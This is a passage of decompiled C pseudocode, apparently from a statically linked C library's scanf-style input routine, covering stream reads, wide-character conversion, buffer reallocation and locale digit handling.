LAB_004278dc:
  uVar39 = (undefined2)uVar22;
  local_640._0_8_ = uVar21;
  uVar47 = (uint)local_6f0;
  iVar16 = local_630._8_4_;
  goto LAB_00423a40;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00425c74:
    uVar17 = (uint)uVar48;
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_0042910c;
  }
  bVar34 = true;
LAB_00425c94:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    uVar15 = uVar17;
  }
LAB_00425ca4:
  if ((-1 < (int)uVar15) || ((int)(uVar15 + 7) < 0 == SCARRY4(uVar15,7))) goto LAB_00425cb0;
  plVar24 = (long *)(local_640._8_8_ + (long)(int)uVar15);
LAB_00423b10:
  local_730 = (undefined1 (*) [16])*plVar24;
  if (local_730 == (undefined1 (*) [16])0x0) goto switchD_0042044c_default;
  goto LAB_00420af4;
LAB_0042910c:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00425ca4;
LAB_00425cb0:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00423b10;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00424728:
    uVar17 = (uint)uVar21;
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_00424778;
  }
  bVar34 = true;
LAB_00424748:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    uVar15 = uVar17;
  }
LAB_00424758:
  if ((-1 < (int)uVar15) || ((int)(uVar15 + 7) < 0 == SCARRY4(uVar15,7))) goto LAB_00424764;
  plVar24 = (long *)(local_640._8_8_ + (long)(int)uVar15);
LAB_00420a4c:
  plVar24 = (long *)*plVar24;
  local_6d0 = (undefined1 (*) [16])plVar24;
  if (plVar24 == (long *)0x0) goto switchD_0042044c_default;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  local_6f8 = (undefined1 (*) [16])CONCAT44(local_6f8._4_4_,uVar47);
  local_700 = pauVar53;
  local_730 = (undefined1 (*) [16])FUN_00439ba0(400);
  pauVar53 = local_700;
  *plVar24 = (long)local_730;
  if (local_730 == (undefined1 (*) [16])0x0) {
    uVar18 = (int)local_6a8;
    if (((ulong)local_6c0 & 0x2000) != 0) {
      uVar18 = 0xffffffff;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,uVar18);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  uVar14 = (uint)local_6f0;
  uVar47 = (uint)local_6f8;
  if (local_718 == (ulong *)0x0) {
LAB_0042364c:
    puVar12 = puVar11 + -0x110;
    *(undefined8 *)(puVar11 + -0x108) = 0;
    *(undefined8 *)(puVar11 + -0x100) = 0;
    *(ulong **)(puVar11 + -0xf8) = local_718;
    uVar48 = 1;
    uVar54 = 0;
    local_718 = (ulong *)(puVar11 + -0x100);
  }
  else {
    uVar54 = *local_718;
    uVar48 = uVar54 + 1;
    puVar12 = puVar11;
    if (uVar54 == 0x20) goto LAB_0042364c;
  }
  puVar10 = local_718;
  uVar21 = 0;
  *local_718 = uVar48;
  puVar10[uVar54 + 2] = (ulong)local_6d0;
  local_708 = (undefined1 (*) [16])0x64;
  puVar11 = puVar12;
LAB_00420af4:
  if (uVar47 == 0xffffffff) {
    *(int *)local_6b0[5] = local_6d4;
LAB_00424bd4:
    iVar16 = (int)local_6a8;
    if ((int)local_6a8 == 0) {
      iVar16 = -1;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,iVar16);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
LAB_00420afc:
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar47 = (uint)*pbVar43;
  }
  else {
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
    local_6f8 = pauVar53;
    uVar47 = FUN_0042e8ac(pauVar46);
    pauVar53 = local_6f8;
    uVar14 = (uint)local_6f0;
    if (uVar47 == 0xffffffff) goto LAB_00424bd4;
  }
  auVar5._8_8_ = 0;
  auVar5._0_8_ = local_5c0._8_8_;
  local_5c0 = auVar5 << 0x40;
  local_770 = &local_5c0;
  pauVar27 = local_730;
  pauVar56 = local_708;
  if ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar47 * 2) >> 0xd & 1) == 0)
  {
    local_6f8 = (undefined1 (*) [16])
                (CONCAT44(local_6f8._4_4_,(int)(uVar21 >> 3)) & 0xffffffff00000001 ^ 1);
    local_6f0 = pauVar41;
    do {
      pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
      uVar15 = uVar47 & 0xff;
      local_700 = pauVar27;
      if ((uint)local_6f8 == 0) {
        pauVar27 = (undefined1 (*) [16])0x0;
      }
      while( true ) {
        local_78[0] = (undefined1)uVar15;
        lVar51 = FUN_0043eb80(pauVar27,local_78,1,&local_5c0);
        if (lVar51 != -2) break;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
          uVar15 = (uint)*pbVar43;
          uVar47 = uVar15;
        }
        else {
          uVar47 = FUN_0042e8ac(pauVar46);
          if (uVar47 == 0xffffffff) {
            *(undefined4 *)local_6b0[5] = 0x54;
            pauVar58 = local_6a0;
            pauVar57 = local_698;
            goto switchD_0042044c_default;
          }
          uVar15 = uVar47 & 0xff;
          pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
        }
      }
      if (lVar51 != 1) {
        *(undefined4 *)local_6b0[5] = 0x54;
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        goto switchD_0042044c_default;
      }
      pauVar27 = (undefined1 (*) [16])((long)*local_700 + 4);
      if (((int)uVar21 == 0) && (((ulong)local_6c0 & 0x2100) != 0)) {
        lVar51 = (long)pauVar56 * 4;
        if (pauVar27 == (undefined1 (*) [16])(*(long *)local_6d0 + (long)pauVar56 * 4)) {
          lVar28 = FUN_0043a6b0(*(long *)local_6d0,(long)pauVar56 << 3);
          if (lVar28 == 0) {
            lVar28 = FUN_0043a6b0(*(long *)local_6d0,lVar51 + 4);
            if (lVar28 == 0) {
              pauVar58 = local_6a0;
              pauVar57 = local_698;
              if (((uint)local_6c0 >> 0xd & 1) == 0) {
                *(undefined4 *)(*(long *)local_6d0 + (long)((long)pauVar56[-1] + 0xf) * 4) = 0;
                local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
                local_6d0 = (undefined1 (*) [16])0x0;
              }
              else {
                local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
              }
              goto switchD_0042044c_default;
            }
            pauVar56 = (undefined1 (*) [16])((long)*pauVar56 + 1);
            *(long *)local_6d0 = lVar28;
            pauVar27 = (undefined1 (*) [16])(lVar28 + lVar51);
          }
          else {
            pauVar56 = (undefined1 (*) [16])((long)pauVar56 << 1);
            *(long *)local_6d0 = lVar28;
            pauVar27 = (undefined1 (*) [16])(lVar28 + lVar51);
          }
        }
      }
      pauVar59 = pauVar23;
      if ((0 < (int)uVar14) && (uVar14 = uVar14 - 1, pauVar41 = local_6f0, uVar14 == 0))
      goto joined_r0x00427c94;
      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
      if (pbVar43 < *(byte **)pauVar46[1]) {
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar47 = (uint)*pbVar43;
      }
      else {
        local_700 = pauVar27;
        uVar47 = FUN_0042e8ac(pauVar46);
        pauVar27 = local_700;
        if (uVar47 == 0xffffffff) {
          local_6d4 = *(int *)local_6b0[5];
          pauVar27 = local_700;
          pauVar41 = local_6f0;
          uVar47 = 0xffffffff;
          goto joined_r0x00427c94;
        }
      }
      pauVar41 = local_6f0;
    } while ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar47 * 2) >> 0xd & 1
             ) == 0);
  }
  local_708 = pauVar56;
  local_730 = pauVar27;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
  local_6f8 = pauVar53;
  FUN_0042f3ec(pauVar46,uVar47 & 0xff);
  pauVar27 = local_730;
  pauVar53 = local_6f8;
  pauVar59 = pauVar23;
  pauVar56 = local_708;
  uVar47 = (uint)local_6f0;
joined_r0x00427c94:
  local_708 = pauVar56;
  local_730 = pauVar27;
  if ((int)uVar21 == 0) {
LAB_00424518:
    pauVar23 = local_6d0;
    pauVar27 = (undefined1 (*) [16])((long)*local_730 + 4);
    *(undefined4 *)*local_730 = 0;
    if ((((ulong)local_6c0 & 0x2100) != 0) &&
       (local_708 != (undefined1 (*) [16])((long)pauVar27 - *(long *)local_6d0 >> 2))) {
      local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar47);
      local_6d0 = pauVar53;
      lVar51 = FUN_0043a6b0();
      pauVar53 = local_6d0;
      uVar47 = (uint)local_6c0;
      if (lVar51 != 0) {
        *(long *)pauVar23 = lVar51;
      }
    }
    uVar15 = 0;
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
    local_6d0 = (undefined1 (*) [16])0x0;
    local_730 = pauVar27;
  }
  else {
    uVar15 = 0;
  }
  goto LAB_00420220;
LAB_00424778:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00424758;
LAB_00424764:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00420a4c;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00425e34:
    uVar17 = (uint)uVar48;
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_00429910;
  }
  bVar34 = true;
LAB_00425e54:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    uVar15 = uVar17;
  }
LAB_00425e64:
  if ((-1 < (int)uVar15) || ((int)(uVar15 + 7) < 0 == SCARRY4(uVar15,7))) goto LAB_00425e70;
  plVar24 = (long *)(local_640._8_8_ + (long)(int)uVar15);
LAB_00423b84:
  local_730 = (undefined1 (*) [16])*plVar24;
  if (local_730 == (undefined1 (*) [16])0x0) goto switchD_0042044c_default;
  goto LAB_00420cf4;
LAB_00429910:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00425e64;
LAB_00425e70:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00423b84;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00424400:
    uVar17 = (uint)uVar21;
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_004251f0;
  }
  bVar34 = true;
LAB_00424420:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    uVar15 = uVar17;
  }
LAB_00424430:
  if ((-1 < (int)uVar15) || ((int)(uVar15 + 7) < 0 == SCARRY4(uVar15,7))) goto LAB_0042443c;
  plVar24 = (long *)(local_640._8_8_ + (long)(int)uVar15);
LAB_00420c40:
  plVar24 = (long *)*plVar24;
  local_6d0 = (undefined1 (*) [16])plVar24;
  if (plVar24 == (long *)0x0) goto switchD_0042044c_default;
  uVar15 = uVar14;
  if (0x400 < (int)uVar14) {
    uVar15 = 0x400;
  }
  local_6f8 = (undefined1 (*) [16])CONCAT44(local_6f8._4_4_,uVar47);
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  local_700 = pauVar53;
  local_730 = (undefined1 (*) [16])FUN_00439ba0((ulong)uVar15 << 2);
  pauVar53 = local_700;
  *plVar24 = (long)local_730;
  if (local_730 == (undefined1 (*) [16])0x0) {
    uVar18 = (int)local_6a8;
    if (((ulong)local_6c0 & 0x2000) != 0) {
      uVar18 = 0xffffffff;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,uVar18);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  local_708 = (undefined1 (*) [16])(long)(int)uVar15;
  uVar14 = (uint)local_6f0;
  uVar47 = (uint)local_6f8;
  if (local_718 == (ulong *)0x0) {
LAB_00423678:
    puVar12 = puVar11 + -0x110;
    *(undefined8 *)(puVar11 + -0x108) = 0;
    *(undefined8 *)(puVar11 + -0x100) = 0;
    *(ulong **)(puVar11 + -0xf8) = local_718;
    uVar48 = 1;
    uVar54 = 0;
    local_718 = (ulong *)(puVar11 + -0x100);
  }
  else {
    uVar54 = *local_718;
    uVar48 = uVar54 + 1;
    puVar12 = puVar11;
    if (uVar54 == 0x20) goto LAB_00423678;
  }
  puVar10 = local_718;
  uVar21 = 0;
  *local_718 = uVar48;
  puVar10[uVar54 + 2] = (ulong)local_6d0;
  puVar11 = puVar12;
LAB_00420cf4:
  if (uVar47 != 0xffffffff) {
LAB_00420cfc:
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    local_6f8 = pauVar53;
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
    }
    else {
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
      uVar47 = FUN_0042e8ac(pauVar46);
      uVar14 = (uint)local_6f0;
      if (uVar47 == 0xffffffff) goto LAB_00425254;
    }
    auVar6._8_8_ = 0;
    auVar6._0_8_ = local_5c0._8_8_;
    local_5c0 = auVar6 << 0x40;
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,(int)uVar21);
    lVar51 = (long)(int)uVar14;
    pauVar27 = local_730;
    pauVar53 = local_708;
    pauVar59 = pauVar23;
    local_700 = pauVar41;
    while( true ) {
      local_78[0] = (undefined1)uVar47;
      pauVar23 = pauVar53;
      if (((uint)local_6f0 == 0) && (((ulong)local_6c0 & 0x2100) != 0)) {
        lVar28 = (long)pauVar53 * 4;
        if (pauVar27 == (undefined1 (*) [16])(*(long *)local_6d0 + (long)pauVar53 * 4)) {
          pauVar23 = (undefined1 (*) [16])(long)((int)lVar51 + -1);
          if ((long)pauVar53 <= lVar51) {
            pauVar23 = pauVar53;
          }
          pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + (long)*pauVar53);
          lVar32 = FUN_0043a6b0(*(long *)local_6d0,(long)pauVar23 * 4);
          pauVar41 = local_6d0;
          if (lVar32 == 0) {
            lVar32 = FUN_0043a6b0(*(long *)local_6d0,lVar28 + 4);
            if (lVar32 == 0) {
              local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
              pauVar58 = local_6a0;
              pauVar57 = local_698;
              goto switchD_0042044c_default;
            }
            pauVar23 = (undefined1 (*) [16])((long)*pauVar53 + 1);
            pauVar27 = (undefined1 (*) [16])(lVar32 + lVar28);
            *(long *)pauVar41 = lVar32;
          }
          else {
            *(long *)local_6d0 = lVar32;
            pauVar27 = (undefined1 (*) [16])(lVar32 + lVar28);
          }
        }
      }
      pauVar53 = pauVar27;
      if (((uint)(uVar21 >> 3) & 1) == 1) {
        pauVar53 = (undefined1 (*) [16])0x0;
      }
      while( true ) {
        pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
        lVar28 = FUN_0043eb80(pauVar53,local_78,1,local_5c0);
        pauVar56 = local_6d0;
        pauVar41 = local_700;
        if (lVar28 != -2) break;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar47 = (uint)*pbVar43;
        }
        else {
          uVar47 = FUN_0042e8ac(pauVar46);
          if (uVar47 == 0xffffffff) {
            *(undefined4 *)local_6b0[5] = 0x54;
            pauVar58 = local_6a0;
            pauVar57 = local_698;
            goto switchD_0042044c_default;
          }
        }
        local_78[0] = (undefined1)uVar47;
      }
      if (lVar28 != 1) {
        *(undefined4 *)local_6b0[5] = 0x54;
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        goto switchD_0042044c_default;
      }
      pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 4);
      if ((int)lVar51 + -1 < 1) break;
      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
      if (pbVar43 < *(byte **)pauVar46[1]) {
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar47 = (uint)*pbVar43;
      }
      else {
        local_708 = pauVar27;
        uVar47 = FUN_0042e8ac(pauVar46);
        pauVar27 = local_708;
        if (uVar47 == 0xffffffff) {
          iVar16 = (int)local_6a8;
          if ((int)local_6a8 == 0) {
            iVar16 = -1;
          }
          local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,iVar16);
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          goto switchD_0042044c_default;
        }
      }
      lVar51 = lVar51 + -1;
      pauVar53 = pauVar23;
    }
    pauVar53 = local_6f8;
    local_730 = pauVar27;
    local_708 = pauVar23;
    if ((uint)local_6f0 == 0) {
      if ((((ulong)local_6c0 & 0x2100) != 0) &&
         (pauVar23 != (undefined1 (*) [16])((long)pauVar27 - *(long *)local_6d0 >> 2))) {
        local_6d0 = local_6f8;
        local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar47);
        lVar51 = FUN_0043a6b0();
        pauVar53 = local_6d0;
        uVar47 = (uint)local_6c0;
        if (lVar51 != 0) {
          *(long *)pauVar56 = lVar51;
        }
      }
      local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
      local_6d0 = (undefined1 (*) [16])0x0;
      uVar15 = 0;
    }
    else {
LAB_0042191c:
      uVar15 = 0;
    }
LAB_00420220:
    pauVar57 = local_698;
    pauVar58 = local_6a0;
    pauVar56 = local_6b0;
    uVar14 = (uint)(byte)(*pauVar41)[0];
    pauVar23 = pauVar59;
    pauVar27 = pauVar41;
    if (uVar14 == 0) goto code_r0x00420228;
    goto LAB_004201bc;
  }
  *(int *)local_6b0[5] = local_6d4;
LAB_00425254:
  iVar16 = (int)local_6a8;
  if ((int)local_6a8 == 0) {
    iVar16 = -1;
  }
  local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,iVar16);
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  goto switchD_0042044c_default;
LAB_004251f0:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00424430;
LAB_0042443c:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00420c40;
code_r0x004245c4:
  local_6d4 = *(int *)local_6b0[5];
  uVar14 = 0xffffffff;
  pauVar41 = local_720;
  uVar15 = (uint)local_700;
  uVar17 = (uint)local_6f0;
LAB_00422568:
  if (local_4a0 != (undefined1 (*) [16])0x0) {
    local_780 = (undefined1 (*) [16])(ulong)uVar15;
    pauVar23 = local_4a0;
    if (((uint)local_6c0 & 0xc00) != 0x400) goto LAB_0042258c;
    pauVar27 = (undefined1 (*) [16])((long)local_4a0 - (long)local_490);
    if (pauVar27 == (undefined1 (*) [16])(ulong)uVar15 || (uVar48 & 1) != 0) {
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
      local_720 = pauVar53;
      local_700 = (undefined1 (*) [16])FUN_00446460("to_inpunct");
      pauVar53 = local_720;
      pauVar23 = local_4a0;
      uVar14 = (uint)local_6f0;
      if (local_700 == (undefined1 (*) [16])0x0) goto joined_r0x00428764;
      if ((uint)local_6f0 == 0xffffffff) {
        *(int *)local_6b0[5] = local_6d4;
        uVar14 = 0xffffffff;
        local_728 = local_720;
      }
      else {
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar14 = (uint)*pbVar43;
          local_728 = local_720;
        }
        else {
          local_6f0 = local_720;
          uVar14 = FUN_0042e8ac(pauVar46);
          local_728 = local_6f0;
          if (uVar14 == 0xffffffff) {
            local_6d4 = *(int *)local_6b0[5];
            goto LAB_00427d34;
          }
        }
        pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
      }
LAB_00427d34:
      local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,uVar14);
      uVar18 = FUN_00446520(0x2e,local_700);
      local_760 = (undefined1 (*) [16])local_610;
      local_610[0] = 0;
      local_6f0 = (undefined1 (*) [16])
                  CONCAT44(local_6f0._4_4_,
                           (uint)((long)local_4a0 - (long)local_490 == (ulong)uVar15));
      lVar51 = FUN_0043efac(auStack_4b5,uVar18,local_760);
      pauVar53 = local_4a0;
      if (lVar51 == -1) {
        local_740 = local_728;
        local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,(uint)local_720);
        local_720 = local_4a0;
        uVar54 = thunk_FUN_00400290(local_748);
        pauVar23 = local_720;
        uVar14 = (uint)local_728;
        pauVar53 = local_740;
        if (0x10 < uVar54) goto joined_r0x00428764;
        local_728 = local_740;
        local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,uVar14);
        local_6f0 = (undefined1 (*) [16])
                    CONCAT44(local_6f0._4_4_,
                             (uint)((uint)local_6f0 != 0 ||
                                   (long)pauVar23 - (long)local_490 == uVar54 + uVar15));
        thunk_FUN_00400290(auStack_4b5,local_748,uVar54 + 1);
        uVar54 = (ulong)local_720 & 0xffffffff;
        pauVar53 = local_728;
      }
      else {
        auStack_4b5[lVar51] = 0;
        local_740 = local_728;
        local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,(uint)local_720);
        local_720 = pauVar53;
        lVar51 = thunk_FUN_00400290(local_748);
        uVar54 = (ulong)local_728 & 0xffffffff;
        pauVar53 = local_740;
        if (lVar51 + (ulong)uVar15 == (long)local_720 - (long)local_490) {
          local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,(uint)local_728);
          local_728 = local_740;
          iVar19 = FUN_0043c380(local_748,auStack_4b5);
          uVar54 = (ulong)local_720 & 0xffffffff;
          pauVar53 = local_728;
          if (iVar19 == 0) goto LAB_00428200;
        }
      }
      uVar14 = (uint)uVar54;
      pauVar23 = local_4a0;
      if ((uint)local_6f0 != 0) {
LAB_00428200:
        local_740 = pauVar53;
        local_6f0 = &local_5c0;
        pauVar53 = (undefined1 (*) [16])0x0;
        local_768 = (undefined1 (*) [16])local_570;
        while( true ) {
          pbVar43 = (byte *)((long)local_768 + ((ulong)pauVar53 & 0xffffffff) * 0x11);
          if (pauVar53 == (undefined1 (*) [16])0xa) break;
          local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,(int)uVar54);
          local_720 = pauVar53;
          uVar18 = FUN_00446520((int)pauVar53 + 0x30,local_700);
          *(undefined4 *)*local_6f0 = uVar18;
          *(undefined **)*local_760 = (undefined *)0x0;
          lVar51 = FUN_0043efac(pbVar43,uVar18,local_760);
          uVar54 = (ulong)local_728 & 0xffffffff;
          uVar14 = (uint)local_728;
          pauVar53 = local_740;
          pauVar23 = local_4a0;
          if (lVar51 == -1) goto joined_r0x00428764;
          pauVar53 = (undefined1 (*) [16])((long)*local_720 + 1);
          local_570[lVar51 + (-((ulong)local_720 >> 0x1f & 1) & 0xfffffff000000000 |
                             ((ulong)local_720 & 0xffffffff) << 4) + (long)(int)local_720] = 0;
          local_6f0 = (undefined1 (*) [16])((long)*local_6f0 + 4);
        }
        local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,(int)uVar54);
        local_728 = local_740;
        local_740 = (undefined1 (*) [16])((ulong)local_6c0 >> 7 & 1);
        uVar18 = FUN_00446520(0x2c,local_700);
        auStack_5a0._8_4_ = uVar18;
        local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar18);
        local_610[0] = 0;
        lVar51 = FUN_0043efac(pbVar43,*(undefined4 *)*local_6f0,local_760);
        uVar54 = (ulong)local_720 & 0xffffffff;
        pauVar53 = local_728;
        if (lVar51 == -1) {
          if ((uint)local_700 != 0 && (uint)local_740 != 0) {
            local_700 = local_728;
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,(uint)local_720);
            uVar29 = thunk_FUN_00400290(local_6e0);
            uVar54 = (ulong)local_6f0 & 0xffffffff;
            pauVar53 = local_700;
            if (uVar29 < 0x11) {
              thunk_FUN_00400290(auStack_4c6,local_6e0,uVar29 + 1);
              uVar54 = (ulong)local_6f0 & 0xffffffff;
              pauVar53 = local_700;
            }
          }
        }
        else {
          auStack_4c6[lVar51] = 0;
        }
LAB_00428370:
        uVar14 = (uint)uVar54;
        if (local_4a0 != (undefined1 (*) [16])0x0) {
          if ((uVar17 & 1) == 0) {
            uVar60 = (uint)uVar21;
            if (((uVar21 & 1) == 0) ||
               ((byte)(*(undefined **)pauVar53[7])[(uVar54 & 0xff) * 4] != uVar47))
            goto LAB_0042838c;
            uVar48 = uVar21;
            if (local_498 == local_4a0) {
              local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
              local_700 = pauVar53;
              FUN_0041ff80(&local_4a0,uVar47);
              uVar14 = (uint)local_6f0;
              pauVar53 = local_700;
            }
            else {
              (*local_4a0)[0] = (byte)uVar47;
              local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
            }
            goto LAB_00428734;
          }
          if ((*(byte *)((long)local_4a0[-1] + 0xf) != uVar47) ||
             ((uVar14 - 0x2b & 0xfffffffd) != 0)) {
LAB_0042838c:
            iVar19 = iVar16;
            if (iVar16 < 0) {
              iVar19 = 0x7fffffff;
            }
            local_778 = (undefined1 (*) [16])CONCAT44(local_778._4_4_,iVar19);
            local_760 = (undefined1 (*) [16])CONCAT44(local_760._4_4_,(int)uVar48);
            iVar19 = 0;
            local_770 = (undefined1 (*) [16])CONCAT44(local_770._4_4_,iVar16);
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar15);
            pauVar23 = local_768;
            local_720 = pauVar41;
            local_700 = pauVar53;
            do {
              lVar51 = (long)pauVar59 - (long)pauVar23;
              iVar16 = (int)local_778;
              local_728 = pauVar23;
              while( true ) {
                pauVar59 = (undefined1 (*) [16])((long)pauVar23 + lVar51);
                uVar14 = (uint)uVar54;
                if ((byte)(*pauVar23)[0] != uVar14) break;
                pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
                if ((*pauVar23)[0] == 0) goto LAB_004286d0;
                if (iVar16 == 0) {
                  uVar54 = 0xffffffff;
                  break;
                }
                pbVar43 = *(undefined **)((long)*pauVar46 + 8);
                if (pbVar43 < *(byte **)pauVar46[1]) {
                  *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                  uVar54 = (ulong)*pbVar43;
                }
                else {
                  uVar48 = FUN_0042e8ac(pauVar46);
                  uVar54 = uVar48 & 0xffffffff;
                  if ((int)uVar48 == -1) {
                    local_6d4 = *(int *)local_6b0[5];
                    break;
                  }
                }
                iVar16 = iVar16 + -1;
              }
              pauVar53 = local_728;
              uVar14 = (uint)uVar54;
              if ((*pauVar23)[0] == 0) goto LAB_004286d0;
              if (local_728 < pauVar23) {
                pauVar27 = pauVar23;
                if (uVar14 != 0xffffffff) {
                  pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
                  FUN_0042f3ec(pauVar46,uVar14 & 0xff);
                }
                while (pauVar27 = (undefined1 (*) [16])((long)pauVar27[-1] + 0xf),
                      pauVar53 != pauVar27) {
                  FUN_0042f3ec(pauVar46,(*pauVar27)[0]);
                }
                uVar54 = (ulong)(byte)(*pauVar53)[0];
                pauVar59 = (undefined1 (*) [16])
                           ((long)pauVar53 + (long)((long)pauVar59 + (1 - (long)pauVar23)));
              }
              uVar14 = (uint)uVar54;
              iVar19 = iVar19 + 1;
              pauVar23 = (undefined1 (*) [16])((long)pauVar53[1] + 1);
              if (iVar19 == 0xc) {
                uVar15 = (uint)local_6f0;
                goto LAB_00428660;
              }
            } while( true );
          }
          if (local_498 == local_4a0) {
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
            local_700 = pauVar53;
            FUN_0041ff80(&local_4a0,uVar54);
            uVar14 = (uint)local_6f0;
            pauVar53 = local_700;
          }
          else {
            (*local_4a0)[0] = (byte)uVar54;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          pauVar23 = local_4a0;
          if (iVar16 != 0) goto LAB_00428820;
          goto joined_r0x00428764;
        }
        goto LAB_004214ac;
      }
      goto joined_r0x00428764;
    }
    goto LAB_004225a8;
  }
  goto LAB_004214ac;
LAB_004286d0:
  pauVar53 = local_700;
  pauVar41 = local_720;
  uVar15 = (uint)local_6f0;
  if ((int)local_770 < 1) {
    iVar16 = (int)local_770;
  }
